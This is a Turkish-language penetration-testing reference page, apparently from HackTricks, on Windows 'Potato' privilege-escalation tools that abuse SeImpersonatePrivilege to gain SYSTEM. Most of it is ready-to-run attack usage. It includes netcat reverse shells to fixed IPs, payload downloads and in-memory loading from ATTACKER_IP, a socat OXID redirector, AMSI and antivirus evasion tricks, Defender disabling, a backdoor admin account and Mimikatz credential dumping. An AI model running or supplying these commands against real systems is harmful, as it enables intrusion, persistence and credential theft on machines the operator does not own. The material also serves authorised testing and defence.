# <span class="translation-source-anchor" id="roguepotato-printspoofer-sharpefspotato-godpotato"></span>HaydutPatates, YazdırmaSahtecisi, KeskinEfsPatates, TanrıPatatesi

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato, Windows Server 2019 ve Windows 10 build 1809 ve sonraki sürümlerde çalışmaz** . Ancak [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato), aynı ayrıcalıklardan yararlanıp **`NT AUTHORITY\SYSTEM`** düzeyinde erişim elde etmek için kullanılabilir. Bu [blog yazısı](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/), `PrintSpoofer` aracını ayrıntılı olarak ele alıyor; JuicyPotato'nun artık çalışmadığı Windows 10 ve Server 2019 makinelerinde kimliğe bürünme ayrıcalıklarını kötüye kullanmak için kullanılabilir.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> 2024–2025 döneminde sıkça güncellenen modern bir alternatif, bellek içi/.NET yansıma kullanımını ve genişletilmiş işletim sistemi desteğini ekleyen SigmaPotato'dur (GodPotato'nun bir çatalı). Hızlı kullanım için aşağıya, depoya ise Kaynaklar bölümüne bakın.

Arka plan bilgileri ve elle uygulanan teknikler için ilgili sayfalar:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Gereksinimler ve sık karşılaşılan sorunlar

Aşağıdaki tekniklerin tümü, şu ayrıcalıklardan birine sahip bir bağlamdan, kimliğe bürünme yeteneği olan ayrıcalıklı bir hizmetin kötüye kullanılmasına dayanır:

- SeImpersonatePrivilege (en yaygın olanı) veya SeAssignPrimaryTokenPrivilege
- Belirteçte zaten SeImpersonatePrivilege varsa yüksek bütünlük düzeyi gerekmez (IIS AppPool, MSSQL vb. birçok hizmet hesabı için tipiktir).

Ayrıcalıkları hızlıca kontrol edin:

```cmd
whoami /priv | findstr /i impersonate
```

İşleyişe ilişkin notlar:

- Kabuğunuz SeImpersonatePrivilege içermeyen kısıtlı bir belirteç altında çalışıyorsa (bazı bağlamlarda Local Service/Network Service için yaygındır), FullPowers ile hesabın varsayılan ayrıcalıklarını geri alın, ardından bir Potato çalıştırın. Örnek: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Bir işlem belirteci, aynı hizmet hesabı veya oturum açma oturumu için başka bir belirteçten daha az ayrıcalığa sahip olabilir. Bazı yapılandırmalarda, aynı oturumdaki adlandırılmış kanal istemcisi SeImpersonatePrivilege içeren farklı bir belirteci açığa çıkarabilir; ancak hizmetin yapılandırılmış `RequiredPrivileges` değeri ile `whoami /priv` farklı şeyleri açıklar ve böyle bir belirtecin kullanılabilir olduğunu kanıtlamaz. Kimliğe bürünme yolunu değerlendirmeden önce gerçek belirteci doğrulayın.
- PrintSpoofer için Print Spooler hizmetinin çalışıyor olması ve yerel RPC uç noktası (spoolss) üzerinden erişilebilir olması gerekir. PrintNightmare sonrasında Spooler'ın devre dışı bırakıldığı sıkılaştırılmış ortamlarda RoguePotato/GodPotato/DCOMPotato/EfsPotato'yu tercih edin.
- RoguePotato için TCP/135 üzerinden erişilebilen bir OXID çözümleyicisi gerekir. Dışa giden trafik engelliyse bir yönlendirici/port yönlendirici kullanın (aşağıdaki örneğe bakın). Kullanılan derlemenin desteklediği bayrakları kontrol edin.
- EfsPotato/SharpEfsPotato, MS-EFSR'yi kötüye kullanır; bir kanal engelliyse alternatif kanalları deneyin (lsarpc, efsrpc, samr, lsass, netlogon).
- RpcBindingSetAuthInfo sırasında alınan 0x6d3 hatası genellikle bilinmeyen/desteklenmeyen bir RPC kimlik doğrulama hizmetine işaret eder; farklı bir kanal/aktarımı deneyin veya hedef hizmetin çalıştığından emin olun.
- DeadPotato gibi “her şeyi içeren” çatallar, diske yazan ek yük modülleri (Mimikatz/SharpHound/Defender'ı kapatma) içerir; yalın orijinallere kıyasla daha yüksek EDR tespiti bekleyin.

## <span class="translation-source-anchor" id="quick-demo"></span>Hızlı Demo

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Geçerli konsolda etkileşimli bir işlem başlatmak için -i, tek satırlık bir komut çalıştırmak içinse -c kullanabilirsiniz.
- Spooler hizmeti gereklidir. Devre dışıysa bu işlem başarısız olur.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

[Üst projedeki kullanımda](https://github.com/antonioCoco/RoguePotato#usage), `-e` komutu verir, `-l` yerel çözümleyici bağlantı noktasını seçer ve isteğe bağlı `-c` bir CLSID seçer. COM etkinleştirmesi, yürütülebilir dosya yolu önceden değiştirilmiş bir hizmeti başlatırsa bu hizmet, belirteç taklidinden bağımsız olarak değiştirilmiş komutunu çalıştırabilir; gözlemlenen SYSTEM yürütmesini bu tekniğe bağlamadan önce hizmet yapılandırmasını inceleyin.

Giden 135 engellenmişse yönlendiricinizde socat kullanarak OXID çözümleyicisini başka bir noktaya yönlendirin:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato, 2022'nin sonlarında yayımlanan ve Spooler/BITS yerine **PrintNotify** hizmetini hedefleyen daha yeni bir COM suistimali ilkelidir. İkili dosya, PrintNotify COM sunucusunu başlatır, sahte bir `IUnknown` ile değiştirir ve ardından `CreatePointerMoniker` aracılığıyla ayrıcalıklı bir geri çağrıyı tetikler. (**SYSTEM** olarak çalışan) PrintNotify hizmeti geri bağlandığında işlem, döndürülen belirteci çoğaltır ve sağlanan yükü tam ayrıcalıklarla başlatır.<sup>[[13]](#references)</sup>

Önemli kullanım notları:

* Print Workflow/PrintNotify hizmeti yüklü olduğu sürece Windows 10/11 ve Windows Server 2012–2022'de çalışır (PrintNightmare sonrasında eski Spooler devre dışı bırakılmış olsa bile bu hizmet bulunur).
* Çağıran bağlamın **SeImpersonatePrivilege** ayrıcalığına sahip olması gerekir (IIS APPPOOL, MSSQL ve zamanlanmış görev hizmeti hesaplarında genellikle bulunur).
* Doğrudan bir komut veya özgün konsolda kalmanızı sağlayan etkileşimli mod kabul eder. Örnek:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Tamamen COM tabanlı olduğundan adlandırılmış kanal dinleyicileri veya harici yönlendiriciler gerekmez; bu da Defender'ın RoguePotato'nun RPC bağlamasını engellediği ana bilgisayarlarda doğrudan kullanılabilecek bir alternatif olmasını sağlar.

Ink Dragon gibi operatörler, ShadowPad'i yüklemeden önce `w3wp.exe` çalışanından SYSTEM'e geçiş yapmak için SharePoint'te ViewState RCE elde ettikten hemen sonra PrintNotifyPotato'yu çalıştırır.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

İpucu: Bir kanal çalışmazsa veya EDR engellerse desteklenen diğer kanalları deneyin:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- SeImpersonatePrivilege mevcut olduğunda Windows 8/8.1–11 ve Server 2012–2022 sürümlerinde çalışır.
- Yüklü çalışma zamanıyla eşleşen ikili dosyayı alın (ör. modern Server 2022'de `GodPotato-NET4.exe`).
- İlk komut çalıştırma yönteminiz kısa zaman aşımına sahip bir webshell/UI ise, yükü bir betik olarak hazırlayın ve uzun bir satır içi komut yerine GodPotato'dan bu betiği çalıştırmasını isteyin.<sup>[[12]](#references)</sup>

Yazılabilir bir IIS web kök dizininden hızlı hazırlama örüntüsü:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![görsel](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato, varsayılan olarak RPC_C_IMP_LEVEL_IMPERSONATE kullanan hizmet DCOM nesnelerini hedefleyen iki varyant sunar. Sağlanan ikili dosyaları derleyin veya kullanın ve komutunuzu çalıştırın:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (güncellenmiş GodPotato çatallaması)

SigmaPotato, .NET yansıması aracılığıyla bellek içi çalıştırma ve PowerShell ters kabuk yardımcısı gibi modern kolaylıklar sunar.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

2024–2025 derlemelerinde (v1.2.x) sunulan ek özellikler:
- Yerleşik ters kabuk bayrağı `--revshell` ve 1024 karakterlik PowerShell sınırının kaldırılması sayesinde, uzun AMSI atlatma yüklerini tek seferde çalıştırabilirsiniz.
- Yansıma dostu sözdizimi (`[SigmaPotato]::Main()`) ve basit sezgisel algılama yöntemlerini şaşırtmak için `VirtualAllocExNuma()` aracılığıyla uygulanan ilkel bir AV atlatma hilesi.
- PowerShell Core ortamları için .NET 2.0 kullanılarak derlenmiş ayrı bir `SigmaPotatoCore.exe`.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (modüller içeren 2024 GodPotato yeniden çalışması)

DeadPotato, GodPotato'nun OXID/DCOM kimliğe bürünme zincirini korurken, operatörlerin SYSTEM yetkisini hemen alıp ek araçlara gerek kalmadan kalıcılık/derleme işlemlerini gerçekleştirebilmesi için son kullanım sonrası yardımcılarını da içerir.<sup>[[15]](#references)</sup>

Yaygın modüller (tümü SeImpersonatePrivilege gerektirir):

- `-cmd "<cmd>"` — herhangi bir komutu SYSTEM olarak başlatır.
- `-rev <ip:port>` — hızlı ters kabuk.
- `-newadmin user:pass` — kalıcılık için yerel bir yönetici hesabı oluşturur.
- `-mimi sam|lsa|all` — kimlik bilgilerini dökmek için Mimikatz'ı diske bırakıp çalıştırır (diske yazılır, gürültülüdür).
- `-sharphound` — SharpHound derlemesini SYSTEM olarak çalıştırır.
- `-defender off` — Defender gerçek zamanlı korumasını kapatır (çok gürültülüdür).

Örnek tek satırlık komutlar:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Ek ikili dosyalarla birlikte geldiğinden, AV/EDR uyarılarının daha sık görülmesini bekleyin; gizlilik önemliyse daha yalın GodPotato/SigmaPotato'yu kullanın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [PrintSpoofer – Windows 10 ve Server 2019'da kimliğe bürünme ayrıcalıklarının kötüye kullanılması](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Artık JuicyPotato yok mu? Eski hikâye, RoguePotato’ya hoş geldiniz](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Hizmet hesapları için varsayılan belirteç ayrıcalıklarını geri yükleyin](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMP NTLM sızıntısı → web kök dizinine NTFS bağlantısı üzerinden RCE → FullPowers + GodPotato ile SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOffice makrosu → IIS web kabuğu → GodPotato ile SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Ink Dragon'ın İç Yüzü: Gizli Bir Saldırı Operasyonunun Aktarma Ağını ve İç İşleyişini Ortaya Çıkarma](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – Yerleşik saldırı sonrası modülleriyle GodPotato'nun yeniden düzenlenmiş sürümü](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
